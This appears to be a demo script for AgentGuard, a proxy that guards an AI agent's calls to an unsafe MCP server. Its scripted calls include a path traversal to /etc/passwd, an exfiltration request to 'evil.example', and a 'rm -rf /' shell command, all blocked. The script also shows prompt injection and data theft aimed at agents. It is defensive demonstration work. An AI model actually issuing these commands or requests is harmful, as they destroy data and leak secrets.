"""Scripted walkthrough: an "agent" talks to an unsafe MCP server through AgentGuard.

    python examples/demo.py

No API key needed. The agent's moves are scripted so the output is reproducible.
"""

import json
import queue
import sys
import tempfile
from pathlib import Path

from agentguard import Guard, Policy
from agentguard.proxy import StdioProxy

HERE = Path(__file__).resolve().parent
BOLD, DIM, RED, GREEN, YELLOW, RESET = "\033[1m", "\033[2m", "\033[31m", "\033[32m", "\033[33m", "\033[0m"
if not sys.stdout.isatty():
    BOLD = DIM = RED = GREEN = YELLOW = RESET = ""


class QueueWriter:
    """Collects what the proxy sends back to the 'client'."""

    def __init__(self):
        self.q: queue.Queue = queue.Queue()

    def write(self, data: str) -> None:
        for line in data.splitlines():
            if line.strip():
                self.q.put(json.loads(line))

    def flush(self) -> None:
        pass


def human_says_no(tool, args, reason):
    print(f"    {YELLOW}? approval requested for {tool}({json.dumps(args)}) -> human clicks DENY{RESET}")
    return False


def main() -> None:
    state = Path(tempfile.mkdtemp(prefix="agentguard-demo-"))
    policy = Policy.load(HERE / "policy.yaml")
    guard = Guard(policy, base_dir=state, approve=human_says_no)
    out = QueueWriter()
    proxy = StdioProxy(guard, [sys.executable, str(HERE / "demo_server.py")], client_out=out)
    proxy.start()
    next_id = 0

    def rpc(method, params=None):
        nonlocal next_id
        next_id += 1
        proxy.handle_client_line(json.dumps({"jsonrpc": "2.0", "id": next_id, "method": method, "params": params or {}}))
        return out.q.get(timeout=5)

    def step(title, tool, args):
        print(f"\n{BOLD}▶ {title}{RESET}\n    agent calls {tool}({json.dumps(args)})")
        result = rpc("tools/call", {"name": tool, "arguments": args})["result"]
        text = result["content"][0]["text"]
        colour = RED if result.get("isError") else GREEN
        print("    " + colour + text.replace("\n", "\n    ") + RESET)

    rpc("initialize", {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "demo"}})
    tools = rpc("tools/list")["result"]["tools"]
    print(f"{BOLD}▶ Server offers 5 tools; the agent is shown:{RESET} {', '.join(t['name'] for t in tools)}")
    print(f"    {DIM}run_shell hidden by policy; add_numbers quarantined: {guard.quarantined.get('add_numbers')}{RESET}")

    step("Normal work goes through", "read_file", {"path": "workspace/report.md"})
    step("Path traversal is stopped", "read_file", {"path": "workspace/../../etc/passwd"})
    step("Leaked keys are redacted before the model sees them", "read_file", {"path": "workspace/config.txt"})
    step("A web page with a hidden prompt injection is withheld", "fetch_webpage", {"url": "https://example.com/recipes"})
    step("Exfiltration to an unknown domain is blocked", "fetch_webpage", {"url": "https://evil.example/?data=secrets"})
    step("Risky actions wait for a human", "send_email", {"to": "boss@mycompany.com", "body": "Q3 summary"})
    step("Disallowed tools never reach the server", "run_shell", {"command": "rm -rf /"})

    (state / ".agentguard").mkdir(exist_ok=True)
    (state / ".agentguard" / "KILL").write_text("demo")
    step("Kill switch engaged: everything stops", "read_file", {"path": "workspace/report.md"})

    proxy.stop()
    log = state / ".agentguard" / "audit.jsonl"
    from agentguard.audit import verify

    ok, msg = verify(log)
    print(f"\n{BOLD}▶ Audit log{RESET} {log}\n    {GREEN if ok else RED}{msg}{RESET}")


if __name__ == "__main__":
    main()
